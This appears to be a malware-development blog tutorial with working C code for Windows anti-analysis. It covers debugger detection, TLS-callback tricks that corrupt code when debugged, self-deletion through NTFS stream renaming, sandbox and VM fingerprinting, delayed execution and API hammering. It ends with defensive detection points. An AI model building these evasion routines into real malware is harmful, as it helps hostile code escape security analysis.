---
title: "Anti-Debugging & Anti-Virtual Environment: evasion techniques for offensive development"
date: 2026-12-19
draft: false
description: "A deep dive into anti-debugging and anti-virtual-environment techniques: debugger detection, self-deletion, sandbox fingerprinting, delayed execution and API hammering, with defensive takeaways."
summary: "How malware detects debuggers, sandboxes and virtual machines to avoid analysis, covering PEB checks, NtQueryInformationProcess, TLS callbacks, self-deletion via NTFS streams, hardware and timing fingerprints, delayed execution and API hammering. Each technique paired with its defensive detection points."
tags: ["malware-dev", "anti-debugging", "anti-analysis", "evasion", "windows", "sandbox-evasion"]
categories: ["Malware Development"]
series: []
---

{{< alert icon="triangle-exclamation" >}}
Educational content. Everything referenced here was studied and tested in an isolated lab, to
understand how this software works. None of it is meant to be used against systems you are not
authorized to test.
{{< /alert >}}

Anti-analysis techniques are ways to prevent security analysts from dissecting malware and finding
static or dynamic signatures and IoCs. Because that information is what powers the detection rules
that catch the sample the next time it appears.

An analyst will always find a way to reverse-engineer the malware. The goal is never to make
analysis impossible, only to make it expensive enough in time that the malware fulfills its mission
or is updated before detection rules are written.

This article covers two families: **anti-debugging** (detecting and obstructing debuggers) and
**anti-virtual environment** (detecting VMs, sandboxes and automated analysis). It is based on
modules 69 through 74 of the Maldev Academy curriculum.

---

## Anti-Debugging techniques

Debugging a malware sample lets an analyst step through its code, observe memory changes and
variable values, and understand its intent. The techniques below detect the presence of a debugger
and alter execution flow: running decoy code, terminating, or corrupting the binary in memory.

### Detection via `IsDebuggerPresent`

The simplest approach: call the WinAPI directly. It returns `TRUE` if a debugger is attached.

```c
if (IsDebuggerPresent()) {
    printf("[i] Debugger detected\n");
    // run harmless code or exit
}
```

This call is well-known and trivially bypassed by tools like **ScyllaHide** (an anti-anti-debug
plugin for xdbg). Even obfuscated through API hashing, it remains suspicious.

### Custom replacement via the PEB (`BeingDebugged`)

Instead of calling `IsDebuggerPresent`, read the `BeingDebugged` field of the PEB (Process
Environment Block) directly through segment registers. No WinAPI call is visible.

```c
BOOL IsDebuggerPresent2() {
#ifdef _WIN64
    PPEB pPeb = (PEB*)(__readgsqword(0x60));
#elif _WIN32
    PPEB pPeb = (PEB*)(__readfsdword(0x30));
#endif

    if (pPeb->BeingDebugged == 1)
        return TRUE;

    return FALSE;
}
```

### Detection via `NtGlobalFlag`

The `NtGlobalFlag` member in the PEB is set to `0x70` when the process is **created by a
debugger**. This value is the combination of three heap flags:

| Flag | Value |
|------|-------|
| `FLG_HEAP_ENABLE_TAIL_CHECK` | `0x10` |
| `FLG_HEAP_ENABLE_FREE_CHECK` | `0x20` |
| `FLG_HEAP_VALIDATE_PARAMETERS` | `0x40` |

```c
BOOL IsDebuggerPresent3() {
#ifdef _WIN64
    PPEB pPeb = (PEB*)(__readgsqword(0x60));
#elif _WIN32
    PPEB pPeb = (PEB*)(__readfsdword(0x30));
#endif

    if (pPeb->NtGlobalFlag == (0x10 | 0x20 | 0x40))
        return TRUE;

    return FALSE;
}
```

{{< alert icon="circle-info" >}}
This method only works when the process was **started from** the debugger. It will not detect a
debugger attached after the process launched.
{{< /alert >}}

### Detection via `NtQueryInformationProcess`

This syscall queries the system about the debug state of a process through two complementary flags:

- **`ProcessDebugPort`** --- returns the debugger's port number. Non-zero means a ring-3 debugger
  is active.
- **`ProcessDebugObjectHandle`** --- returns a handle to the debug object. Non-zero means active
  debugging. The error code `0xC0000353` (`STATUS_PORT_NOT_SET`) means no debugger is present.

```c
BOOL NtQIPDebuggerCheck() {

    NTSTATUS                    STATUS              = NULL;
    fnNtQueryInformationProcess pNtQIP              = NULL;
    DWORD64                     dwIsDebuggerPresent = NULL;
    DWORD64                     hProcessDebugObject = NULL;

    pNtQIP = (fnNtQueryInformationProcess)GetProcAddress(
        GetModuleHandle(TEXT("NTDLL.DLL")),
        "NtQueryInformationProcess"
    );

    // Check 1: ProcessDebugPort
    STATUS = pNtQIP(GetCurrentProcess(), ProcessDebugPort,
        &dwIsDebuggerPresent, sizeof(DWORD64), NULL);

    if (STATUS == 0x0 && dwIsDebuggerPresent != NULL)
        return TRUE;

    // Check 2: ProcessDebugObjectHandle
    STATUS = pNtQIP(GetCurrentProcess(), ProcessDebugObjectHandle,
        &hProcessDebugObject, sizeof(DWORD64), NULL);

    if (hProcessDebugObject != NULL)
        return TRUE;

    return FALSE;
}
```

### Detection via hardware breakpoints

Hardware breakpoints use the processor's debug registers (`Dr0`--`Dr3`). When an analyst sets one,
these registers contain the watched memory address. Read them with `GetThreadContext`:

```c
BOOL HardwareBpCheck() {

    CONTEXT Ctx = { .ContextFlags = CONTEXT_DEBUG_REGISTERS };

    if (!GetThreadContext(GetCurrentThread(), &Ctx))
        return FALSE;

    if (Ctx.Dr0 != NULL || Ctx.Dr1 != NULL ||
        Ctx.Dr2 != NULL || Ctx.Dr3 != NULL)
        return TRUE;

    return FALSE;
}
```

### Detection via blacklisted processes

Enumerate running processes with `CreateToolhelp32Snapshot` and compare against a hardcoded list of
known debugger names:

```c
WCHAR* g_BlackListedDebuggers[] = {
    L"x64dbg.exe",
    L"ida.exe",
    L"ida64.exe",
    L"VsDebugConsole.exe",
    L"msvsmon.exe"
};
```

The strings should be obfuscated via string hashing so that debugger names in the binary do not
become IoCs themselves.

### Breakpoint detection via timing checks

When an analyst sets a breakpoint, execution pauses. Measure the elapsed time between two code
points to detect that pause.

**Method 1: `GetTickCount64`** (millisecond resolution)

```c
BOOL TimeTickCheck1() {
    DWORD dwTime1 = GetTickCount64();

    /* ... code between measurements ... */

    DWORD dwTime2 = GetTickCount64();

    if ((dwTime2 - dwTime1) > 50)
        return TRUE;  // breakpoint detected

    return FALSE;
}
```

**Method 2: `QueryPerformanceCounter`** (nanosecond resolution)

```c
BOOL TimeTickCheck2() {
    LARGE_INTEGER Time1 = { 0 }, Time2 = { 0 };

    QueryPerformanceCounter(&Time1);
    /* ... code ... */
    QueryPerformanceCounter(&Time2);

    if ((Time2.QuadPart - Time1.QuadPart) > 100000)
        return TRUE;

    return FALSE;
}
```

### Detection via `DebugBreak`

`DebugBreak` raises an `EXCEPTION_BREAKPOINT`. If a debugger is present it intercepts the exception
before our `__except` block. Otherwise, our code handles it:

```c
BOOL DebugBreakCheck() {
    __try {
        DebugBreak();
    }
    __except (GetExceptionCode() == EXCEPTION_BREAKPOINT
        ? EXCEPTION_EXECUTE_HANDLER
        : EXCEPTION_CONTINUE_SEARCH) {
        return FALSE; // handled by us = no debugger
    }
    return TRUE; // intercepted by the debugger
}
```

### Detection via `OutputDebugString`

This API sends a string to the debugger. If the call succeeds (`GetLastError` returns 0), a
debugger consumed the string:

```c
BOOL OutputDebugStringCheck() {
    SetLastError(1);  // non-zero to avoid false positives
    OutputDebugStringW(L"MalDev Academy");

    if (GetLastError() == 0)
        return TRUE;  // debugger present

    return FALSE;
}
```

---

## TLS Callbacks for anti-debugging

TLS (Thread Local Storage) callbacks are functions defined in the TLS directory of a PE file that
execute **before** `main()`. This makes them an ideal vector for anti-analysis code that runs before
the debugger even sets its breakpoints.

```text
PE loaded into memory
        |
DLL imports resolved
        |
TLS Callbacks execute   <-- anti-debug here
        |
main() runs
```

### The detection principle

When a debugger starts a process, it automatically installs a software breakpoint (`0xCC` = `INT 3`
instruction) at the entry point. The TLS callback reads the first byte of `main` and checks whether
it was modified:

```text
TLS callback executes first
        |
*(BYTE*)main == 0xCC ?
        |
   YES --> VirtualProtect() + memset(main, 0xFF, 0x500)
        |   --> Debugger crashes (invalid instruction)
        |
   NO  --> Normal payload execution
```

### Setup

| Step | Action |
|------|--------|
| 1. Prototype | Declare functions with signature `VOID f(PVOID, DWORD, PVOID)` |
| 2. TLS directory | `#pragma comment(linker, "/INCLUDE:_tls_used")` |
| 3. Segments | Place in `.CRT$XLB`, `.CRT$XLC`... (never `.CRT$XLA`, reserved) |
| 4. Force reference | `#pragma comment(linker, "/INCLUDE:SymbolName")` |

{{< alert icon="circle-info" >}}
**Compilation trap:** without modification, Visual Studio wraps `main` in `mainCRTStartup`. The
debugger sets its breakpoint on `mainCRTStartup`, not on `main`, causing the detection to fail. The
CRT startup must be removed via compiler configuration.
{{< /alert >}}

---

## Self-deletion: erasing the binary from disk

An advanced anti-forensic technique: the malware deletes itself from disk **while still running in
memory**. This prevents analysts from recovering the binary for later analysis.

### The problem

Windows prevents deleting an executable file while its process is active (`ERROR_ACCESS_DENIED`).

### The solution: exploiting NTFS Alternate Data Streams

Every NTFS file has a default data stream called `:$DATA`. The trick is to rename this stream, then
mark the file for deletion:

```text
Step 1: CreateFileW (DELETE access)
   --> Get a handle to our own executable
         |
Step 2: SetFileInformationByHandle (FileRenameInfo)
   --> Rename :$DATA to :NewName
         |
Step 3: Close and reopen the handle
   --> Refresh the data stream
         |
Step 4: SetFileInformationByHandle (FileDispositionInfo)
   --> Mark for deletion on handle close
         |
Result: Binary erased from disk,
        process keeps running in memory
```

### Implementation

```c
#define NEW_STREAM L":Maldev"

BOOL DeleteSelf() {
    WCHAR                 szPath[MAX_PATH * 2] = { 0 };
    FILE_DISPOSITION_INFO Delete               = { 0 };
    HANDLE                hFile                = INVALID_HANDLE_VALUE;
    PFILE_RENAME_INFO     pRename              = NULL;
    const wchar_t*        NewStream            = (const wchar_t*)NEW_STREAM;
    SIZE_T                sRename              = sizeof(FILE_RENAME_INFO)
                                               + wcslen(NewStream) * sizeof(wchar_t);

    pRename = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sRename);
    Delete.DeleteFile            = TRUE;
    pRename->FileNameLength      = wcslen(NewStream) * sizeof(wchar_t);
    RtlCopyMemory(pRename->FileName, NewStream, pRename->FileNameLength);

    GetModuleFileNameW(NULL, szPath, MAX_PATH * 2);

    // Open + rename the data stream
    hFile = CreateFileW(szPath, DELETE | SYNCHRONIZE,
        FILE_SHARE_READ, NULL, OPEN_EXISTING, NULL, NULL);
    SetFileInformationByHandle(hFile, FileRenameInfo, pRename, sRename);
    CloseHandle(hFile);

    // Reopen + mark for deletion
    hFile = CreateFileW(szPath, DELETE | SYNCHRONIZE,
        FILE_SHARE_READ, NULL, OPEN_EXISTING, NULL, NULL);
    SetFileInformationByHandle(hFile, FileDispositionInfo, &Delete,
        sizeof(Delete));
    CloseHandle(hFile);

    HeapFree(GetProcessHeap(), 0, pRename);
    return TRUE;
}
```

### Windows 11 adaptation

The original implementation leaves the filename on disk under Windows 11. The fix uses:

- `FileDispositionInfoEx` instead of `FileDispositionInfo`
- Flags `FILE_DISPOSITION_FLAG_DELETE | FILE_DISPOSITION_FLAG_POSIX_SEMANTICS`
- Stream name randomization via `_rdrand32_step` to avoid collisions

---

## Anti-virtual-environment techniques

Sandboxes and analysis VMs have characteristics that distinguish them from real physical machines.
No single technique is 100% reliable on its own --- it is their **combination** that strengthens
detection.

### Hardware specifications

Analysis VMs often have minimal resources. Three indicators are checked:

**CPU count:**

```c
SYSTEM_INFO SysInfo = { 0 };
GetSystemInfo(&SysInfo);
if (SysInfo.dwNumberOfProcessors < 2)
    // VM likely
```

**RAM:**

```c
MEMORYSTATUSEX MemStatus = { .dwLength = sizeof(MEMORYSTATUSEX) };
GlobalMemoryStatusEx(&MemStatus);
if ((DWORDLONG)MemStatus.ullTotalPhys <= (DWORD)(2 * 1073741824))
    // less than 2 GB = VM likely
```

**USB history:**

```c
HKEY  hKey = NULL;
DWORD dwUsbNumber = NULL;
RegOpenKeyExA(HKEY_LOCAL_MACHINE,
    "SYSTEM\\ControlSet001\\Enum\\USBSTOR",
    NULL, KEY_READ, &hKey);
RegQueryInfoKeyA(hKey, NULL, NULL, NULL,
    &dwUsbNumber, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
if (dwUsbNumber < 2)
    // fewer than 2 USBs ever mounted = VM likely
```

### Screen resolution

Sandboxes often use standardized, atypical resolutions. The malware enumerates monitors with
`EnumDisplayMonitors` and checks whether the resolution matches common standards (1920x1080,
2560x1440, etc.).

```c
BOOL CALLBACK ResolutionCallback(HMONITOR hMonitor, HDC hdc,
                                  LPRECT lpRect, LPARAM ldata) {
    MONITORINFO MI = { .cbSize = sizeof(MONITORINFO) };
    GetMonitorInfoW(hMonitor, &MI);

    int X = MI.rcMonitor.right  - MI.rcMonitor.left;
    int Y = MI.rcMonitor.top    - MI.rcMonitor.bottom;
    if (X < 0) X = -X;
    if (Y < 0) Y = -Y;

    if ((X != 1920 && X != 2560 && X != 1440) ||
        (Y != 1080 && Y != 1200 && Y != 1600 && Y != 900))
        *((BOOL*)ldata) = TRUE; // sandbox detected

    return TRUE;
}
```

### Executable filename

Sandboxes often rename samples by their hash (MD5/SHA256), producing names with many digits. If the
executable name contains more than 3 digits, it is suspicious:

```c
BOOL ExeDigitsInNameCheck() {
    CHAR  Path[MAX_PATH * 3];
    DWORD dwNumberOfDigits = 0;

    GetModuleFileNameA(NULL, Path, MAX_PATH * 3);
    CHAR* cName = PathFindFileNameA(Path);

    for (int i = 0; i < lstrlenA(cName); i++)
        if (isdigit(cName[i])) dwNumberOfDigits++;

    return (dwNumberOfDigits > 3);
}
```

### Number of running processes

A real Windows machine typically has 60--70+ processes. A minimal sandbox has far fewer:

```c
BOOL CheckMachineProcesses() {
    DWORD adwProcesses[1024];
    DWORD dwReturnLen = 0;

    EnumProcesses(adwProcesses, sizeof(adwProcesses), &dwReturnLen);
    DWORD dwNmbrOfPids = dwReturnLen / sizeof(DWORD);

    if (dwNmbrOfPids < 50)
        return TRUE; // sandbox likely

    return FALSE;
}
```

### User interaction

Sandboxes often run headless (no physical peripherals, no human interaction). The malware installs a
mouse hook and monitors clicks over a given period. Fewer than 5 clicks in 20 seconds indicates an
automated environment:

```c
#define MONITOR_TIME 20000

HHOOK g_hMouseHook    = NULL;
DWORD g_dwMouseClicks = 0;

LRESULT CALLBACK HookEvent(int nCode, WPARAM wParam, LPARAM lParam) {
    if (wParam == WM_LBUTTONDOWN ||
        wParam == WM_RBUTTONDOWN ||
        wParam == WM_MBUTTONDOWN) {
        g_dwMouseClicks++;
    }
    return CallNextHookEx(g_hMouseHook, nCode, wParam, lParam);
}

// Install the hook
g_hMouseHook = SetWindowsHookExW(WH_MOUSE_LL,
    (HOOKPROC)HookEvent, NULL, NULL);

// After MONITOR_TIME ms:
if (g_dwMouseClicks <= 5)
    // sandbox likely
```

---

## Delayed execution techniques

Sandboxes have analysis time limits (often 2--5 minutes). Delaying payload execution beyond that
limit means the binary is never analyzed in its active state.

### Detecting fast-forwards

Modern sandboxes fast-forward delays through API hooking. The countermeasure is to verify that time
actually elapsed by comparing two `GetTickCount64` calls. If `T1 - T0 < dwMilliSeconds`, the delay
was accelerated --- we are in a sandbox.

```c
BOOL DelayFunction(DWORD dwMilliSeconds) {
    DWORD T0 = GetTickCount64();

    /* ... delay code ... */

    DWORD T1 = GetTickCount64();

    if ((DWORD)(T1 - T0) < dwMilliSeconds)
        return FALSE;  // fast-forwarded = sandbox
    return TRUE;
}
```

### Four delay methods

| Method | Level | Advantage |
|--------|-------|-----------|
| `WaitForSingleObject` | WinAPI (kernel32) | Simple, waits on an empty event from `CreateEvent` |
| `MsgWaitForMultipleObjectsEx` | WinAPI (user32) | Varies the API to avoid static signatures |
| `NtWaitForSingleObject` | Syscall (ntdll) | Bypasses userland hooks on kernel32 |
| `NtDelayExecution` | Syscall (ntdll) | Native equivalent of `Sleep`, no handle needed |

**Example with `NtDelayExecution`:**

```c
BOOL DelayExecutionVia_NtDE(FLOAT ftMinutes) {
    DWORD              dwMilliSeconds    = ftMinutes * 60000;
    LARGE_INTEGER      DelayInterval     = { 0 };
    LONGLONG           Delay             = dwMilliSeconds * 10000;
    fnNtDelayExecution pNtDelayExecution = (fnNtDelayExecution)
        GetProcAddress(GetModuleHandle(L"NTDLL.DLL"), "NtDelayExecution");

    DelayInterval.QuadPart = -Delay;  // negative 100-ns intervals

    DWORD _T0 = GetTickCount64();
    pNtDelayExecution(FALSE, &DelayInterval);
    DWORD _T1 = GetTickCount64();

    if ((DWORD)(_T1 - _T0) < dwMilliSeconds)
        return FALSE; // sandbox fast-forwarded

    return TRUE;
}
```

{{< alert icon="circle-info" >}}
`NtWaitForSingleObject` and `NtDelayExecution` use 100-nanosecond intervals as negative values.
The formula is: `ticks = -(dwMilliSeconds * 10000)`.
{{< /alert >}}

---

## API Hammering

API hammering is a sandbox bypass technique that rapidly calls random, legitimate WinAPIs to serve
two purposes simultaneously:

1. **Delay execution** to exhaust the sandbox's analysis time
2. **Drown malicious calls** in noise of benign API calls on the call stack

### Why file I/O operations?

The file I/O APIs (`CreateFileW`, `WriteFile`, `ReadFile`) are naturally time-consuming when
handling large data volumes (~1 MB per cycle) and are perfectly legitimate. Unlike a single
`Sleep(300000)` which is trivial to detect, API hammering generates thousands of I/O calls that
resemble normal application behavior. Sandboxes cannot easily fast-forward real disk operations.

### The loop process

Each cycle performs:

1. `CreateFileW` --- create a `.tmp` file
2. `HeapAlloc` + `memset` --- generate ~1 MB of random data
3. `WriteFile` --- write to the file
4. `CloseHandle` --- close the handle
5. `CreateFileW` --- reopen with `FILE_FLAG_DELETE_ON_CLOSE`
6. `ReadFile` --- read back the data
7. `HeapFree` --- free the buffer
8. `CloseHandle` --- close = delete the file

No trace remains on disk. Each cycle consumes real CPU time.

### Calibration

1000 cycles take roughly 5 seconds. The conversion macro:

```c
#define SECTOSTRESS(i) ( (int)i * 194 )

// Delay for 5 seconds worth of cycles:
ApiHammering(SECTOSTRESS(5));
```

### Background thread mode

API hammering can also run indefinitely in a separate thread to pollute the call stack throughout
the payload's execution:

```c
// -1 = infinite loop
CreateThread(NULL, NULL,
    (LPTHREAD_START_ROUTINE)ApiHammering,
    (LPVOID)-1, NULL, &dwThreadId);
```

---

## Defensive perspective

Each offensive technique presents detectable indicators on the defense side. These are the anchor
points for writing detection rules.

### Detecting anti-debugging

- Calls to `NtQueryInformationProcess` with debug flags
- Direct PEB reads through segment registers
- Suspicious process enumeration (searching for known debugger names)
- Timing loops with `GetTickCount64` / `QueryPerformanceCounter`
- `OutputDebugString` calls followed by `GetLastError`

### Detecting self-deletion

- Calls to `SetFileInformationByHandle` with `FileRenameInfo` + `FileDispositionInfo`
- NTFS data stream renaming (`:$DATA` to an arbitrary name)
- An active process with no corresponding binary on disk --- memory dump required

### Detecting anti-virtualization

- Cluster of calls to `GetSystemInfo` + `GlobalMemoryStatusEx` + `USBSTOR` registry reads
- `EnumDisplayMonitors` calls with resolution verification
- Mouse hooks (`SetWindowsHookExW`) with click counters

### Detecting API hammering

- Repeated creation and deletion of the same `.tmp` file (Sysmon Event ID 11/23)
- Fixed-size writes with random data to the temp folder
- `CreateEvent` + `WaitForSingleObject` with timeout > 120,000 ms
- Dynamic resolution of `NtDelayExecution` via `GetProcAddress`

### Building a resistant analysis sandbox

| Parameter | Recommendation |
|-----------|----------------|
| CPU | Minimum 2 vCPUs |
| RAM | Minimum 4 GB |
| Resolution | 1920 x 1080 |
| USB | Simulate history in the `USBSTOR` registry key |
| Naming | Do not rename samples to their hash before execution |
| Activity | Simulate mouse clicks, movements, keystrokes |
| Processes | Preload processes to exceed 60 |

Tools like **FLARE VM** and **Cuckoo/CAPE Sandbox** already integrate some of these countermeasures.

---

## References

- [Maldev Academy](https://maldevacademy.com/) --- Modules 69--74
- Microsoft documentation: [NtQueryInformationProcess](https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntqueryinformationprocess), [SetFileInformationByHandle](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-setfileinformationbyhandle)
- [@jonaslyk](https://twitter.com/jonaslyk) --- Self-deletion technique
